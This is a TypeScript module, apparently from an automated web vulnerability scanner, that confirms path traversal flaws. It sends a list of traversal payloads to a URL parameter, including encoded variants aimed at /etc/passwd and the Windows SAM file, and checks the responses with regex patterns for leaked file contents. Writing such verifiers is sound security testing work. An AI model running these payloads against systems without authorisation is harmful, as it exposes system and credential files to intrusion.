// Path Traversal vulnerability verifier

import type { PotentialVulnerability } from '../llm/types.js';
import type { VerificationResult, Evidence, TestedPayload } from './types.js';

// Common path traversal payloads
const PATH_TRAVERSAL_PAYLOADS = [
  '../../../etc/passwd',
  '..\\..\\..\\windows\\system32\\config\\sam',
  '....//....//....//etc/passwd',
  '..%2f..%2f..%2fetc/passwd',
  '..%252f..%252f..%252fetc/passwd',
  '/etc/passwd',
  'C:\\Windows\\System32\\config\\SAM',
  '....\\....\\....\\windows\\win.ini',
];

// Detection patterns for successful path traversal
const PATH_TRAVERSAL_INDICATORS = [
  /root:.*:0:0:/i,  // Unix /etc/passwd
  /\[boot loader\]/i,  // Windows boot.ini
  /\[fonts\]/i,  // Windows win.ini
  /; for 16-bit app support/i,  // Windows system.ini
  /daemon:.*:1:1:/i,  // Unix passwd
  /nobody:.*:65534:/i,  // Unix passwd
];

export interface PathTraversalTestOptions {
  maxPayloads?: number;
  timeout?: number;
}

/**
 * Test for path traversal vulnerability
 */
export async function testPathTraversal(
  url: string,
  paramName: string,
  options?: PathTraversalTestOptions
): Promise<VerificationResult> {
  const maxPayloads = options?.maxPayloads || 5;
  const testedPayloads: TestedPayload[] = [];
  let confirmed = false;
  let evidence: Evidence | undefined;

  const payloadsToTest = PATH_TRAVERSAL_PAYLOADS.slice(0, maxPayloads);

  for (const payload of payloadsToTest) {
    try {
      const testUrl = buildTestUrl(url, paramName, payload);
      const response = await fetchWithTimeout(testUrl, options?.timeout || 10000);
      const responseText = await response.text();

      const isVulnerable = checkPathTraversalSuccess(responseText);

      testedPayloads.push({
        payload,
        success: isVulnerable,
        response: responseText.substring(0, 500),
      });

      if (isVulnerable && !confirmed) {
        confirmed = true;
        evidence = {
          payload,
          request: `GET ${testUrl}`,
          response: responseText.substring(0, 1000),
          explanation: `Path traversal successful - file content detected with payload "${payload}"`,
        };
      }
    } catch (error) {
      testedPayloads.push({
        payload,
        success: false,
        response: `Error: ${(error as Error).message}`,
      });
    }
  }

  return {
    vulnerability: createPathTraversalVulnerability(url, paramName),
    confirmed,
    evidence,
    testedPayloads,
  };
}

/**
 * Check if path traversal was successful
 */
function checkPathTraversalSuccess(response: string): boolean {
  for (const pattern of PATH_TRAVERSAL_INDICATORS) {
    if (pattern.test(response)) {
      return true;
    }
  }
  return false;
}

/**
 * Build test URL with payload
 */
function buildTestUrl(baseUrl: string, paramName: string, payload: string): string {
  const url = new URL(baseUrl);
  url.searchParams.set(paramName, payload);
  return url.toString();
}

/**
 * Create path traversal vulnerability object
 */
function createPathTraversalVulnerability(url: string, paramName: string): PotentialVulnerability {
  return {
    type: 'path_traversal',
    location: url,
    selector: `param:${paramName}`,
    confidence: 0.5,
    reasoning: `Parameter ${paramName} may be vulnerable to path traversal`,
  };
}

/**
 * Fetch with timeout
 */
async function fetchWithTimeout(url: string, timeout: number): Promise<Response> {
  const controller = new AbortController();
  const timeoutId = setTimeout(() => controller.abort(), timeout);

  try {
    return await fetch(url, { signal: controller.signal });
  } finally {
    clearTimeout(timeoutId);
  }
}

export { PATH_TRAVERSAL_PAYLOADS, PATH_TRAVERSAL_INDICATORS };
